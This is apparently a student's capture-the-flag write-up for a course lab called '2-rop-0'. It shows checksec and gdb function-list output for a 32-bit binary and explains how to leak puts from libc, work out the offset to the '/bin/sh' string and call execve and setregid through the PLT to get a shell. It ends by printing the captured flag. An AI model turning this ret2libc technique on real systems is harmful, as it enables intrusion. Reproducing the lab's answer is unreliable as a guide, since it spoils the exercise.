We get the buffer size is `0x8c`
Now this time we need to do something else to leak the libc base.
Notice here when we do checksec:
```
[*] '/home/xxr230000/unit3/2-rop-0/2-rop-0'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x8048000)
```
We run `info functions`
```
0x0804834c  _init
0x08048380  read@plt
0x08048390  printf@plt
0x080483a0  puts@plt
0x080483b0  __libc_start_main@plt
0x080483c0  execve@plt
0x080483d0  prctl@plt
0x080483e0  setregid@plt
0x080483f0  __gmon_start__@plt
0x08048400  _start
0x08048440  _dl_relocate_static_pie
0x08048450  __x86.get_pc_thunk.bx
0x08048460  deregister_tm_clones
0x080484a0  register_tm_clones
0x080484e0  __do_global_dtors_aux
0x08048510  frame_dummy
0x08048516  set_dumpable
0x0804853e  some_function
0x08048576  input_func
0x0804862f  main
0x0804865d  __x86.get_pc_thunk.ax
0x08048670  __libc_csu_init
0x080486d0  __libc_csu_fini
0x080486d4  _fini
```
We have 
`0x080483c0  execve@plt`, `0x080483e0  setregid@plt`
These will not change, we can just directly call these two functions using `elf.plt.execve` and `elf.plt.setregid`

What we need to do is to get the /bin/sh address.
We use the same way to lead the buffer and the the puts real address.
With that puts real address, it should be returning us puts if you do x/s puts_real_address.
Notice here that, the distance between /bin/sh and puts real address inside libc will not change, so we use:
`binsh_addr = puts_leaked_libc_address + distance_to_/bin/sh`
We do 
`search /bin/sh` in gdb we get the address of `/bin/sh`
We use `puts_leaked_libc_address` address - `/bin/sh` address.
We get the distance to `/bin/sh`
So now, everytime we leak puts' address, we can add that offset to get the `/bin/sh`'s address. And we construct our payload exactly like what we did before.

We should be able to get the flag:
```
[DEBUG] Sent 0x9 bytes:
    b'cat flag\n'
[DEBUG] Received 0x1c bytes:
    b'cs6332{p0p_pOp_PoP_P0P_RET}\n'
cs6332{p0p_pOp_PoP_P0P_RET}
```